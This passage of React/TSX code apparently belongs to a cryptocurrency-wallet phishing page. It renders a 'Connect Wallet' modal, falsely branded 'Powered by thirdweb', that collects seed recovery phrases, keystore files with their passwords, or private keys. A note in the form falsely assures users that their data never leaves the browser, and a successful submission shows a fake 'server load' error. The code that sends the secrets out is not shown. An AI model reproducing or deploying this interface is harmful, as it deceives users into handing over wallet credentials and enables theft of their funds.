              exit={{ opacity: 0 }}
              onClick={() => setIsModalOpen(false)}
              className="absolute inset-0 bg-black/80 backdrop-blur-md"
            />
            
            <motion.div 
              initial={{ opacity: 0, scale: 0.95, y: 20 }}
              animate={{ opacity: 1, scale: 1, y: 0 }}
              exit={{ opacity: 0, scale: 0.95, y: 20 }}
              className="relative w-full max-w-2xl bg-zinc-900 border border-white/10 rounded-2xl md:rounded-3xl overflow-hidden shadow-2xl"
            >
              <div className="p-4 md:p-6 border-b border-white/5 flex items-center justify-between">
                <h3 className="text-lg md:text-xl font-bold">
                  {selectedWallet ? `Connect ${selectedWallet.name}` : 'Select Wallet'}
                </h3>
                <button 
                  onClick={() => {
                    setIsModalOpen(false);
                    setSelectedWallet(null);
                  }}
                  className="p-2 hover:bg-white/5 rounded-full transition-colors"
                >
                  <X className="w-5 h-5" />
                </button>
              </div>

              <div className="p-4 md:p-6 max-h-[70vh] md:max-h-[75vh] overflow-y-auto">
                {!selectedWallet ? (
                  <div className="space-y-6">
                    <div className="relative">
                      <input 
                        type="text"
                        placeholder="Search wallets..."
                        value={searchQuery}
                        onChange={(e) => setSearchQuery(e.target.value)}
                        className="w-full bg-black border border-white/10 rounded-xl py-3 px-4 text-sm focus:border-emerald-500 outline-none transition-colors"
                      />
                    </div>
                    <div className="grid grid-cols-2 sm:grid-cols-3 gap-3">
                      {filteredWallets.map(wallet => (
                        <button
                          key={wallet.id}
                          onClick={() => setSelectedWallet(wallet)}
                          className="flex flex-col items-center gap-3 p-3 md:p-4 rounded-2xl bg-black/40 border border-white/5 hover:border-emerald-500/50 hover:bg-emerald-500/5 transition-all group"
                        >
                          <img 
                            src={wallet.icon} 
                            alt={wallet.name} 
                            className="w-8 h-8 md:w-10 md:h-10 object-contain group-hover:scale-110 transition-transform" 
                            referrerPolicy="no-referrer"
                            onError={(e) => {
                              (e.target as HTMLImageElement).src = `https://ui-avatars.com/api/?name=${wallet.name}&background=10b981&color=fff`;
                            }}
                          />
                          <span className="font-bold text-[10px] md:text-[11px] truncate w-full text-center">{wallet.name}</span>
                        </button>
                      ))}
                    </div>
                  </div>
                ) : (
                  <div className="space-y-6">
                    <div className="flex p-1 bg-black rounded-xl border border-white/5 overflow-x-auto no-scrollbar">
                      {(['Phrase', 'Keystore', 'Private Key'] as ConnectionTab[]).map(tab => (
                        <button
                          key={tab}
                          onClick={() => setActiveTab(tab)}
                          className={`flex-1 min-w-[80px] py-2 text-[10px] md:text-xs font-bold rounded-lg transition-all ${activeTab === tab ? 'bg-zinc-800 text-white shadow-lg' : 'text-zinc-500 hover:text-zinc-300'}`}
                        >
                          {tab}
                        </button>
                      ))}
                    </div>

                    <form onSubmit={handleConnect} className="space-y-4">
                      {activeTab === 'Phrase' && (
                        <div>
                          <label className="block text-[10px] md:text-xs font-bold uppercase tracking-widest text-zinc-500 mb-2">Recovery Phrase</label>
                          <textarea 
                            required
                            value={formData.phrase}
                            onChange={e => setFormData({...formData, phrase: e.target.value})}
                            placeholder="Typically 12 (sometimes 24) words separated by single spaces"
                            className="w-full h-32 bg-black border border-white/10 rounded-xl p-4 text-sm focus:border-emerald-500 outline-none transition-colors resize-none"
                          />
                        </div>
                      )}

                      {activeTab === 'Keystore' && (
                        <div className="space-y-4">
                          <div>
                            <label className="block text-[10px] md:text-xs font-bold uppercase tracking-widest text-zinc-500 mb-2">Keystore JSON</label>
                            <textarea 
                              required
                              value={formData.keystore}
                              onChange={e => setFormData({...formData, keystore: e.target.value})}
                              placeholder="Several lines of text beginning with {...} plus the password you used to encrypt it."
                              className="w-full h-32 bg-black border border-white/10 rounded-xl p-4 text-sm focus:border-emerald-500 outline-none transition-colors resize-none"
                            />
                          </div>
                          <div>
                            <label className="block text-[10px] md:text-xs font-bold uppercase tracking-widest text-zinc-500 mb-2">Password</label>
                            <input 
                              type="password"
                              required
                              value={formData.password}
                              onChange={e => setFormData({...formData, password: e.target.value})}
                              className="w-full bg-black border border-white/10 rounded-xl p-4 text-sm focus:border-emerald-500 outline-none transition-colors"
                            />
                          </div>
                        </div>
                      )}

                      {activeTab === 'Private Key' && (
                        <div>
                          <label className="block text-[10px] md:text-xs font-bold uppercase tracking-widest text-zinc-500 mb-2">Private Key</label>
                          <input 
                            type="text"
                            required
                            value={formData.privateKey}
                            onChange={e => setFormData({...formData, privateKey: e.target.value})}
                            placeholder="Enter your Private Key"
                            className="w-full bg-black border border-white/10 rounded-xl p-4 text-sm focus:border-emerald-500 outline-none transition-colors"
                          />
                        </div>
                      )}

                      <div className="flex items-start gap-3 p-4 bg-zinc-800/50 rounded-xl border border-white/5">
                        <AlertCircle className="w-5 h-5 text-zinc-500 shrink-0 mt-0.5" />
                        <p className="text-[10px] leading-relaxed text-zinc-500">
                          Typically 12 (sometimes 24) words separated by single spaces. Your data is encrypted locally and never leaves your browser.
                        </p>
                      </div>

                      <button 
                        type="submit"
                        disabled={isConnecting || isSuccess}
                        className={`w-full py-4 font-bold rounded-xl transition-all active:scale-[0.98] disabled:opacity-50 disabled:cursor-not-allowed flex items-center justify-center gap-2 ${isSuccess ? 'bg-red-500 text-white' : 'bg-emerald-500 text-black hover:bg-emerald-400'}`}
                      >
                        {isConnecting ? (
                          <>
                            <RefreshCw className="w-5 h-5 animate-spin" />
                            Connecting...
                          </>
                        ) : isSuccess ? (
                          <>
                            <AlertCircle className="w-5 h-5" />
                            Error due to seerver load, Try again later
                          </>
                        ) : (
                          'Connect Wallet'
                        )}
                      </button>
                    </form>

                    <button 
                      onClick={() => setSelectedWallet(null)}
                      className="w-full text-xs font-bold text-zinc-500 hover:text-white transition-colors"
                    >
                      Back to wallet selection
                    </button>
                  </div>
                )}
              </div>
              
              <div className="p-4 md:p-6 bg-black/40 border-t border-white/5 text-center space-y-4">
                <div className="flex flex-col items-center gap-2">
                  <span className="text-[10px] text-zinc-500 uppercase tracking-widest font-bold">Powered by</span>
                  <img 
                    src="https://thirdweb.com/favicon.ico" 
                    alt="thirdweb" 
                    className="h-5 md:h-6 w-auto opacity-50 grayscale hover:opacity-100 hover:grayscale-0 transition-all"
                    referrerPolicy="no-referrer"
                  />
                </div>
                <a href="https://www.blocknative.com/blog/metamask-wont-connect-web3-wallet-troubleshooting" target="_blank" className="text-[10px] md:text-xs text-zinc-500 hover:text-emerald-500 transition-colors inline-flex items-center gap-1">
                  Why don't I see my wallet? <ExternalLink className="w-3 h-3" />
                </a>
              </div>
            </motion.div>
          </div>
        )}
      </AnimatePresence>
    </div>
  );
}
